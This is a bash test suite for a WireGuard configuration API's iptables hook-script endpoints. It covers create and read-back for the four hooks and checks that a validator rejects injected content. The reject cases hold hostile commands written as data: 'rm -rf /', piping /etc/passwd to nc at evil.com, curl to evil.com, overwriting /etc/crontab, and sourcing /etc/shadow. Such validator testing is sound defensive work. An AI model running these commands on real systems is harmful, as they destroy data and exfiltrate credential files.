#!/bin/bash
# IPTables hook-script API tests (jq-free, logged, strict)
# Exercises "create script when empty" + read-back for PreUp/PostUp/PreDown/PostDown
# plus validator-reject cases for shell injection / path traversal.
set -uo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
source "$SCRIPT_DIR/test_helpers.sh"

init_suite "iptables_scripts"

echo "=========================================="
echo "IPTables Script API Tests (incl. empty script create + validator rejects)"
echo "=========================================="
echo ""

ensure_session || exit 1
echo ""

# ── Create a minimal config with no hook scripts ─────────────────────────────
test_config_name="TI_$(date +%s | cut -c6-)"
random_octet=$(test_random_subnet_octet)
api GET "/api/getConfigurations" >/dev/null
api POST "/api/addConfiguration" \
    "{\"ConfigurationName\":\"${test_config_name}\",\"Address\":\"10.${random_octet}.0.1/24\",\"ListenPort\":$(test_pick_free_listen_port 63100 63199),\"PrivateKey\":\"\",\"Protocol\":\"wg\"}"
if ! assert_ok "Create test config for iptables"; then
    finish_suite "IPTables Script API"
    exit $?
fi
sleep 1

# Valid script content for subsequent reject tests
VALID_CONTENT='#!/bin/bash\nWIREGUARD_INTERFACE=wg0\nWIREGUARD_LAN=10.0.0.1/24\nMASQUERADE_INTERFACE=eth0\n_SCRIPT=\"$0\"\nSCRIPT_DIR=\"${_SCRIPT%/*}\"\nsource \"$SCRIPT_DIR/../_postup_base.sh\"\niptables -A $CHAIN_NAME -s $WIREGUARD_LAN -i $WIREGUARD_INTERFACE -j ACCEPT\n'

# hook -> marker text embedded in the created script
test_hook() {
    local hook="$1" marker="$2" attempt
    # Valid JSON: newline escaped as \n; no quotes/backslashes in content.
    local content="#!/bin/bash\n# ${marker}\n"

    api POST "/api/updateConfigTables${hook}" \
        "{\"configurationName\":\"${test_config_name}\",\"content\":\"${content}\"}"
    if assert_ok "Create ${hook} when empty"; then
        assert_field_present "${hook} create returns path" "path"
    fi

    # The config watcher may swap in a registry snapshot taken just before the
    # update above (the hook path is persisted to the .conf file too, so the
    # next watcher pass restores it). Retry briefly instead of failing on that
    # reload race, which shows up under the parallel hammer.
    for attempt in 1 2 3; do
        api POST "/api/getConfigTables${hook}" \
            "{\"configurationName\":\"${test_config_name}\"}"
        if [ "$HTTP_STATUS" = "200" ] && [ "$(json_status)" = "true" ]; then
            break
        fi
        [ "$attempt" -lt 3 ] && sleep 1
    done
    if assert_ok "Get ${hook} after create"; then
        assert_body_contains "${hook} content persisted" "$marker"
    fi
}

test_hook "PreUp"    "PreUp test from API"
test_hook "PostDown" "PostDown test from API"
test_hook "PostUp"   "PostUp test from API"
test_hook "PreDown"  "PreDown test from API"

# ── Validator reject cases ───────────────────────────────────────────────────
echo ""
echo "--- Validator reject cases ---"
echo ""

test_reject() {
    local label="$1" content="$2"
    api POST "/api/updateConfigTablesPostUp" \
        "{\"configurationName\":\"${test_config_name}\",\"content\":\"${content}\"}"
    assert_status_false "${label}"
}

# Shell metacharacters
test_reject "Reject semicolon injection"        '#!/bin/bash\n; rm -rf /\n'
test_reject "Reject backtick injection"         '#!/bin/bash\n`id`\n'
test_reject "Reject pipe injection"             '#!/bin/bash\ncat /etc/passwd | nc evil.com 4444\n'
test_reject "Reject command substitution"       '#!/bin/bash\n$(curl evil.com)\n'
test_reject "Reject redirect injection"         '#!/bin/bash\necho hacked > /etc/crontab\n'

# Disallowed commands
test_reject "Reject curl in script"             '#!/bin/bash\ncurl http://evil.com\n'
test_reject "Reject python -c injection"        '#!/bin/bash\npython -c \"import os; os.system(\\\"id\\\")\"\n'

# Path traversal in source
test_reject "Reject source path traversal"      '#!/bin/bash\nsource \"../../etc/shadow\"\n'

# Valid content must still pass
echo ""
echo "--- Validator accept case ---"
api POST "/api/updateConfigTablesPostUp" \
    "{\"configurationName\":\"${test_config_name}\",\"content\":\"${VALID_CONTENT}\"}"
assert_ok "Accept valid iptables script"

# ── Cleanup ──────────────────────────────────────────────────────────────────
api POST "/api/deleteConfiguration" "{\"Name\":\"${test_config_name}\"}"
assert_ok "Cleanup test configuration"

finish_suite "IPTables Script API"
exit $?
